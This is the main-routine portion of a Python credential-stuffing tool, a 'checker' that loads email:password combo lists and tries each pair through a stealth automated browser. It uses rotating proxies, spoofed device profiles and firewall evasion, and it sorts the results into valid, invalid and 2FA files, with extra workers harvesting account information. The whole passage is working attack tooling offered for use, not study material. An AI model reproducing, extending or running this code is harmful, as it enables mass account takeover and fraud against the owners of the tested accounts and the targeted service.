            return (default in ("y", "yes")) if r == "" else r in ("y", "yes")


async def async_main():
    global HEADLESS, NUM_CONTEXTS, BATCH_RESET_ACCOUNTS, PROXY_ENABLED, PROXY_FILE, OUTPUT_DIR, DEBUG

    if not _HAS_BROWSER or launch_async is None:
        console.print("[bold red][!] `cloakbrowser` not installed. Run: pip install cloakbrowser[/bold red]")
        return

    pa = argparse.ArgumentParser(description="your python files is ready Checker")
    pa.add_argument("combo", nargs="?", default="")
    pa.add_argument("--workers", type=int, default=0)
    pa.add_argument("--batch-reset", type=int, default=0)
    pa.add_argument("--headless", action="store_true", default=None)
    pa.add_argument("--out", type=str, default="")
    pa.add_argument("--proxy", action="store_true", default=None)
    pa.add_argument("--no-proxy", action="store_true", default=False)
    pa.add_argument("--proxy-file", type=str, default="")
    pa.add_argument("--no-prompt", action="store_true")
    args = pa.parse_args()

    if args.no_prompt or (args.combo and args.workers > 0):
        combo_input = args.combo or "combo.txt"
        NUM_CONTEXTS = max(1, min(MAX_CONTEXTS, args.workers or 3))
        BATCH_RESET_ACCOUNTS = max(0, args.batch_reset if args.batch_reset > 0 else 25)
        HEADLESS = args.headless if args.headless is not None else True
        if args.out:
            OUTPUT_DIR = os.path.join(BASE, args.out.replace(" ", "_"))
        if args.no_proxy: PROXY_ENABLED = False
        elif args.proxy:  PROXY_ENABLED = True
        if args.proxy_file:
            PROXY_FILE = (args.proxy_file if os.path.isabs(args.proxy_file)
                          else os.path.join(BASE, args.proxy_file))
    else:
        os.system("cls" if os.name == "nt" else "clear")
        console.print("\n[bold magenta]✦ your python files is ready • DOGGYSTYLE & NAKAHIGA • shitt bby ✦[/bold magenta]")
        console.print("[cyan]COLLECTION TIER + SMART WAF + LONG-RUN SAFE[/cyan]\n")
        combo_input = _ask("Combo File", "combo.txt")
        NUM_CONTEXTS = _ask_int(f"Contexts (1-{MAX_CONTEXTS})", 3, 1, MAX_CONTEXTS)
        BATCH_RESET_ACCOUNTS = _ask_int("Batch Reset every N accounts", 25, 0, 100000)
        HEADLESS = _ask_yn("Headless", "y")
        out_name = _ask("Output folder", "output").replace(" ", "_")
        OUTPUT_DIR = os.path.join(BASE, out_name)
        if _ask_yn("Enable proxy rotation?", "n"):
            PROXY_ENABLED = True
            pf = _ask("Proxy file", "proxies.txt")
            PROXY_FILE = pf if os.path.isabs(pf) else os.path.join(BASE, pf)
        else:
            PROXY_ENABLED = False

    os.makedirs(OUTPUT_DIR, exist_ok=True)
    combo_path = combo_input if os.path.isabs(combo_input) else os.path.join(BASE, combo_input)
    if not os.path.exists(combo_path):
        console.print(f"[red][!] File not found: {combo_path}[/red]")
        return

    done_emails = set()
    for fname in ("valid.txt", "invalid.txt", "2fa.txt"):
        fpath = os.path.join(OUTPUT_DIR, fname)
        if os.path.exists(fpath):
            with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    if line.startswith("Login: "):
                        done_emails.add(line.split("Login: ", 1)[1].split(":", 1)[0].strip().lower())
                    elif line.startswith("USERNAME:PASS -> "):
                        done_emails.add(line.split(" -> ", 1)[1].split(":", 1)[0].strip().lower())
                    elif ":" in line:
                        done_emails.add(line.split(":", 1)[0].strip().lower())

    skipped, combos = 0, []
    with open(combo_path, "r", encoding="utf-8", errors="ignore") as f:
        for ln in f:
            ln = ln.lstrip("\ufeff").strip()
            if ":" in ln:
                acc, pwd = ln.split(":", 1)
                acc, pwd = acc.strip(), pwd.strip()
                if acc and acc.lower() not in done_emails:
                    combos.append((acc, pwd))
                elif acc:
                    skipped += 1

    console.print(f"\n[green][*] Loaded {len(combos):,} combos.[/green]")
    if skipped > 0:
        console.print(f"[yellow][*] Skipped {skipped} already checked accounts.[/yellow]")
    if not combos:
        console.print("[yellow][*] Nothing to check.[/yellow]")
        return

    dm = None
    if _HAS_INFO and DeviceManager:
        dm = DeviceManager(DEVICES_FILE if os.path.isfile(DEVICES_FILE) else None)
        src = "devices.txt" if os.path.isfile(DEVICES_FILE) else "built-in fallback"
        console.print(f"[green][*] DeviceManager loaded ({len(dm.devices)} devices, {src}).[/green]")

    proxy_assignments = [None] * NUM_CONTEXTS
    rotator = None
    if PROXY_ENABLED:
        raw_proxies = load_proxies(PROXY_FILE)
        if not raw_proxies:
            console.print(f"[red][!] Proxy mode enabled but no proxies found in {PROXY_FILE}.[/red]")
            return
        console.print(f"[cyan][*] Testing {len(raw_proxies)} proxies...[/cyan]")
        test_browser = await _launch_browser_locked(headless=True)
        try:
            good = await test_proxies(raw_proxies, test_browser)
        finally:
            await _safe_close(test_browser)
        if not good:
            console.print("[red][!] No working proxies found. Aborting.[/red]")
            return
        good_proxies = [p for _, p in good]
        rotator = ProxyRotator(good_proxies, proxy_file=PROXY_FILE)
        proxy_assignments = [good_proxies[i % len(good_proxies)] for i in range(NUM_CONTEXTS)]
        inc_stat("proxies", len(raw_proxies))
        inc_stat("proxy_working", len(good_proxies))
        console.print(f"[green][*] {len(good_proxies)}/{len(raw_proxies)} working proxies ready.[/green]")

    with _STATS_LOCK:
        for k in _STATS: _STATS[k] = 0
        for k in _COLLECTION_COUNTS: _COLLECTION_COUNTS[k] = 0

    worker_count = min(NUM_CONTEXTS, len(combos))
    combo_queue = asyncio.Queue()
    info_queue = asyncio.Queue()
    for c_item in combos: combo_queue.put_nowait(c_item)
    for _ in range(worker_count): combo_queue.put_nowait(None)

    console.print("[green][*] Initializing Browser...[/green]")
    browser = await _launch_browser_locked(headless=HEADLESS)

    active_login_workers = [worker_count]
    dashboard = LiveDashboard(len(combos))
    coordinator = BatchTabCoordinator(worker_count, dashboard=dashboard)
    dashboard.add_log("your python files is ready • DOGGYSTYLE & NAKAHIGA • shitt bby!", "cyan")

    tasks = []
    try:
        with Live(dashboard.render(), refresh_per_second=16, screen=False, console=console) as live:
            for i in range(worker_count):
                tasks.append(asyncio.create_task(
                    login_worker(i, combo_queue, info_queue, browser, dashboard,
                                 active_login_workers,
                                 proxy=proxy_assignments[i] if PROXY_ENABLED else None,
                                 rotator=rotator, coordinator=coordinator)))
            for i in range(4):
                tasks.append(asyncio.create_task(
                    info_worker(i, info_queue, combo_queue, dashboard,
                                _INFO_EXECUTOR, dm, active_login_workers)))
            while any(not t.done() for t in tasks):
                live.update(dashboard.render())
                await asyncio.sleep(0.06)
            live.update(dashboard.render())
    finally:
        for t in tasks:
            if not t.done(): t.cancel()
        if tasks:
            await asyncio.gather(*tasks, return_exceptions=True)
        await coordinator.close_all_managed(initial_browser=browser)
        await _safe_close(browser)

    console.print("\n[bold green][+] your python files is ready — FINISHED. Check output folder.[/bold green]")


def main():
    while True:
        try:
            asyncio.run(async_main())
            break
        except KeyboardInterrupt:
            console.print("\n[yellow][-] Stopped by user.[/yellow]")
            break
        except Exception as exc:
            console.print(f"\n[yellow][!] Loop recovered from {type(exc).__name__} — restarting in 2s...[/yellow]")
            time.sleep(2)


if __name__ == "__main__":
    main()